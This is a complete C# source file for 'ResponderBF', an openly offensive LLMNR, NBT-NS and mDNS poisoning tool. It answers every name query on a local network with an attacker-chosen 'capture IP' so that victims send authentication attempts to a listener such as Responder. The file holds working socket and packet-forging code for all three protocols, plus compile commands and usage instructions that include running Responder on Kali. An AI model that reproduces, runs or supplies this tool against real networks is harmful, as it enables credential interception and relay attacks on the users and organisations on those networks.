// ResponderBF.cs — Responder's Best Friend
// LLMNR / NBT-NS / mDNS poisoner — redirects all name queries to capture IP.
//
// Compile:
//   C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /out:ResponderBF.exe ResponderBF.cs
//
// Usage:
//   ResponderBF.exe -ip <capture_ip> -a [-v] [-o log.txt]
//   Run as Administrator.
//
// On Kali: sudo responder -I eth0  (or any SMB/HTTP capture listener)

using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;

class ResponderBF
{
    static IPAddress    s_ip;
    static bool         s_verbose;
    static StreamWriter s_log;
    static readonly object s_lk = new object();

    static void Main(string[] args)
    {
        bool doAll = false, doL = false, doN = false, doM = false;
        string ipStr = null, logFile = null;

        for (int i = 0; i < args.Length; i++)
            switch (args[i].ToLower())
            {
                case "-ip":    ipStr    = args[++i]; break;
                case "-a":     doAll    = true;      break;
                case "-llmnr": doL      = true;      break;
                case "-nbtns": doN      = true;      break;
                case "-mdns":  doM      = true;      break;
                case "-v":     s_verbose = true;     break;
                case "-o":     logFile   = args[++i]; break;
            }

        if (ipStr == null || !IPAddress.TryParse(ipStr, out s_ip))
        {
            Console.WriteLine(
                "ResponderBF — Responder's Best Friend\n" +
                "Poisons LLMNR/NBT-NS/mDNS — all name queries redirected to your capture IP.\n\n" +
                "  ResponderBF.exe -ip <capture_ip> [-a] [-llmnr] [-nbtns] [-mdns] [-v] [-o log.txt]\n\n" +
                "  -ip <ip>  Your Kali / listener IP (receives auth attempts)\n" +
                "  -a        Enable all protocols (recommended)\n" +
                "  -llmnr    LLMNR  UDP 5355\n" +
                "  -nbtns    NBT-NS UDP 137\n" +
                "  -mdns     mDNS   UDP 5353\n" +
                "  -v        Verbose (show every query)\n" +
                "  -o <f>    Log to file\n\n" +
                "Run as Administrator. On Kali: sudo responder -I eth0 -wrf"
            );
            return;
        }

        if (doAll) doL = doN = doM = true;
        if (!doL && !doN && !doM)
        {
            Console.Error.WriteLine("[-] No protocol selected — use -a or -llmnr/-nbtns/-mdns");
            return;
        }

        if (logFile != null)
            s_log = new StreamWriter(logFile, append: true) { AutoFlush = true };

        Log($"[*] ResponderBF | Redirect IP: {s_ip}");
        Console.CancelKeyPress += (_, e) =>
        {
            e.Cancel = true;
            Log("[*] Stopping...");
            s_log?.Close();
            Environment.Exit(0);
        };

        var threads = new List<Thread>();
        if (doL) threads.Add(Launch("LLMNR",  LLMNRWorker));
        if (doN) threads.Add(Launch("NBT-NS", NBTNSWorker));
        if (doM) threads.Add(Launch("mDNS",   MDNSWorker));

        Log("[*] Press Ctrl+C to stop");
        foreach (var t in threads) t.Join();
    }

    static Thread Launch(string name, ThreadStart fn)
    {
        var t = new Thread(fn) { IsBackground = true, Name = name };
        t.Start();
        return t;
    }

    // ──────────────────────────────── LLMNR ──────────────────────────────────
    // RFC 4795: UDP 5355, multicast 224.0.0.252
    // Response echoes the question section (QDCOUNT=1) per RFC requirement.

    static void LLMNRWorker()
    {
        Socket sock = null;
        try
        {
            sock = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, ProtocolType.Udp);
            sock.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
            sock.Bind(new IPEndPoint(IPAddress.Any, 5355));
            sock.SetSocketOption(SocketOptionLevel.IP, SocketOptionName.AddMembership,
                new MulticastOption(IPAddress.Parse("224.0.0.252"), IPAddress.Any));
            Log("[+] LLMNR  UDP/5355 ready");
        }
        catch (Exception ex) { Log($"[-] LLMNR bind failed: {ex.Message}"); return; }

        var buf = new byte[2048];
        while (true)
        {
            EndPoint from = new IPEndPoint(IPAddress.Any, 0);
            int n;
            try { n = sock.ReceiveFrom(buf, ref from); }
            catch { break; }

            var pkt = Copy(buf, n);
            var src = (IPEndPoint)from;

            ThreadPool.QueueUserWorkItem(_ =>
            {
                if (pkt.Length < 12) return;
                ushort flags = R16(pkt, 2);
                if ((flags & 0x8000) != 0) return; // response — skip

                int pos = 12;
                string qname = ReadName(pkt, ref pos);
                if (qname.Length == 0 || pos + 4 > pkt.Length) return;
                ushort qtype = R16(pkt, pos);
                if (qtype != 1 && qtype != 28) return; // A / AAAA only

                if (s_verbose) Log($"[LLMNR] {src.Address} asks: {qname}");
                try { sock.SendTo(BuildLLMNR(R16(pkt, 0), qname, s_ip), src); }
                catch (Exception ex) { if (s_verbose) Log($"[LLMNR] send error: {ex.Message}"); return; }
                Log($"[LLMNR] {qname} → {s_ip}  [{src.Address}]");
            });
        }
    }

    static byte[] BuildLLMNR(ushort id, string name, IPAddress ip)
    {
        var m = new MemoryStream();
        W16(m, id);
        m.Write(new byte[] { 0x80, 0x00 }, 0, 2); // QR=1, no error
        W16(m, 1); W16(m, 1); W16(m, 0); W16(m, 0); // QDCOUNT=1 ANCOUNT=1
        // Question (echoed per RFC 4795 §2.4)
        PutName(m, name); W16(m, 1); W16(m, 1);
        // Answer: A record
        PutName(m, name); W16(m, 1); W16(m, 1);
        W32(m, 30); W16(m, 4);
        m.Write(ip.GetAddressBytes(), 0, 4);
        return m.ToArray();
    }

    // ──────────────────────────────── NBT-NS ─────────────────────────────────
    // RFC 1002: UDP 137, NB query type 0x0020

    static void NBTNSWorker()
    {
        Socket sock = null;
        try
        {
            sock = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, ProtocolType.Udp);
            sock.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
            sock.Bind(new IPEndPoint(IPAddress.Any, 137));
            Log("[+] NBT-NS UDP/137  ready");
        }
        catch (Exception ex) { Log($"[-] NBT-NS bind failed: {ex.Message}"); return; }

        var buf = new byte[512];
        while (true)
        {
            EndPoint from = new IPEndPoint(IPAddress.Any, 0);
            int n;
            try { n = sock.ReceiveFrom(buf, ref from); }
            catch { break; }

            var pkt = Copy(buf, n);
            var src = (IPEndPoint)from;

            ThreadPool.QueueUserWorkItem(_ =>
            {
                // 12 header + 1 len(0x20) + 32 encoded + 1 null + 2 type + 2 class = 50
                if (pkt.Length < 50) return;
                ushort flags = R16(pkt, 2);
                if ((flags & 0x8000) != 0) return; // response — skip
                if (pkt[12] != 0x20) return;        // encoded name must be 32 bytes
                ushort qtype = R16(pkt, 46);
                if (qtype != 0x0020) return;         // NB type only

                string qname = NBTName(pkt, 13);
                if (s_verbose) Log($"[NBTNS] {src.Address} asks: {qname}");
                try { sock.SendTo(BuildNBTNS(R16(pkt, 0), pkt, 13, s_ip), src); }
                catch (Exception ex) { if (s_verbose) Log($"[NBTNS] send error: {ex.Message}"); return; }
                Log($"[NBTNS] {qname} → {s_ip}  [{src.Address}]");
            });
        }
    }

    static byte[] BuildNBTNS(ushort id, byte[] q, int nameOff, IPAddress ip)
    {
        var m = new MemoryStream();
        W16(m, id);
        m.Write(new byte[] { 0x85, 0x00 }, 0, 2); // QR=1, AA=1, no error
        W16(m, 0); W16(m, 1); W16(m, 0); W16(m, 0);
        // Echo name from query
        m.WriteByte(0x20); m.Write(q, nameOff, 32); m.WriteByte(0x00);
        W16(m, 0x0020); W16(m, 0x0001); // TYPE NB, CLASS IN
        W32(m, 30);
        W16(m, 6); W16(m, 0x0000); // RDLENGTH=6, NB-FLAGS unique B-node
        m.Write(ip.GetAddressBytes(), 0, 4);
        return m.ToArray();
    }

    // ──────────────────────────────── mDNS ───────────────────────────────────
    // RFC 6762: UDP 5353, multicast 224.0.0.251, ID=0, QDCOUNT=0 in responses

    static void MDNSWorker()
    {
        var mdnsGroup = new IPEndPoint(IPAddress.Parse("224.0.0.251"), 5353);
        Socket sock = null;
        try
        {
            sock = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, ProtocolType.Udp);
            sock.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
            sock.Bind(new IPEndPoint(IPAddress.Any, 5353));
            sock.SetSocketOption(SocketOptionLevel.IP, SocketOptionName.AddMembership,
                new MulticastOption(IPAddress.Parse("224.0.0.251"), IPAddress.Any));
            Log("[+] mDNS   UDP/5353 ready");
        }
        catch (Exception ex) { Log($"[-] mDNS bind failed: {ex.Message}"); return; }

        var buf = new byte[2048];
        while (true)
        {
            EndPoint from = new IPEndPoint(IPAddress.Any, 0);
            int n;
            try { n = sock.ReceiveFrom(buf, ref from); }
            catch { break; }

            var pkt = Copy(buf, n);
            var src = (IPEndPoint)from;

            ThreadPool.QueueUserWorkItem(_ =>
            {
                if (pkt.Length < 12) return;
                ushort flags = R16(pkt, 2);
                if ((flags & 0x8000) != 0) return; // response — skip

                int pos = 12;
                string qname = ReadName(pkt, ref pos);
                if (qname.Length == 0 || pos + 4 > pkt.Length) return;
                ushort qtype = R16(pkt, pos);
                if (qtype != 1 && qtype != 28) return; // A / AAAA only

                if (s_verbose) Log($"[mDNS]  {src.Address} asks: {qname}");
                try { sock.SendTo(BuildMDNS(qname, s_ip), mdnsGroup); }
                catch (Exception ex) { if (s_verbose) Log($"[mDNS]  send error: {ex.Message}"); return; }
                Log($"[mDNS]  {qname} → {s_ip}  [{src.Address}]");
            });
        }
    }

    static byte[] BuildMDNS(string name, IPAddress ip)
    {
        var m = new MemoryStream();
        W16(m, 0); // ID must be 0 for mDNS
        m.Write(new byte[] { 0x84, 0x00 }, 0, 2); // QR=1, AA=1
        W16(m, 0); W16(m, 1); W16(m, 0); W16(m, 0); // QDCOUNT=0 ANCOUNT=1
        PutName(m, name); W16(m, 1); W16(m, 0x8001); // TYPE A, CLASS IN + cache-flush
        W32(m, 30); W16(m, 4);
        m.Write(ip.GetAddressBytes(), 0, 4);
        return m.ToArray();
    }

    // ──────────────────────────────── DNS name helpers ────────────────────────

    static string ReadName(byte[] d, ref int p)
    {
        var parts = new List<string>();
        for (int g = 0; g < 64 && p < d.Length; g++)
        {
            byte len = d[p];
            if (len == 0) { p++; break; }
            if ((len & 0xC0) == 0xC0) { p += 2; break; } // compression pointer
            p++;
            if (p + len > d.Length) break;
            parts.Add(Encoding.ASCII.GetString(d, p, len));
            p += len;
        }
        return string.Join(".", parts);
    }

    static void PutName(Stream s, string name)
    {
        foreach (var part in name.Split('.'))
        {
            if (part.Length == 0) continue;
            s.WriteByte((byte)part.Length);
            var b = Encoding.ASCII.GetBytes(part);
            s.Write(b, 0, b.Length);
        }
        s.WriteByte(0);
    }

    // NBT-NS name decoding: each char = 2 bytes, each byte = nibble + 0x41
    static string NBTName(byte[] d, int off)
    {
        var sb = new StringBuilder();
        for (int i = 0; i < 15; i++) // 15 chars + 1 service type byte
        {
            int idx = off + i * 2;
            if (idx + 1 >= d.Length) break;
            char c = (char)(((d[idx] - 0x41) << 4) | (d[idx + 1] - 0x41));
            if (c <= ' ') break; // space = padding
            sb.Append(c);
        }
        return sb.ToString();
    }

    // ──────────────────────────────── Byte helpers ────────────────────────────

    static byte[] Copy(byte[] src, int n)
    {
        var b = new byte[n];
        Buffer.BlockCopy(src, 0, b, 0, n);
        return b;
    }

    static ushort R16(byte[] d, int i) => (ushort)((d[i] << 8) | d[i + 1]);
    static void W16(Stream s, ushort v) { s.WriteByte((byte)(v >> 8)); s.WriteByte((byte)v); }
    static void W32(Stream s, uint v)   { W16(s, (ushort)(v >> 16)); W16(s, (ushort)v); }

    // ──────────────────────────────── Logging ────────────────────────────────

    static void Log(string msg)
    {
        var line = $"[{DateTime.Now:HH:mm:ss}] {msg}";
        lock (s_lk) { Console.WriteLine(line); s_log?.WriteLine(line); }
    }
}
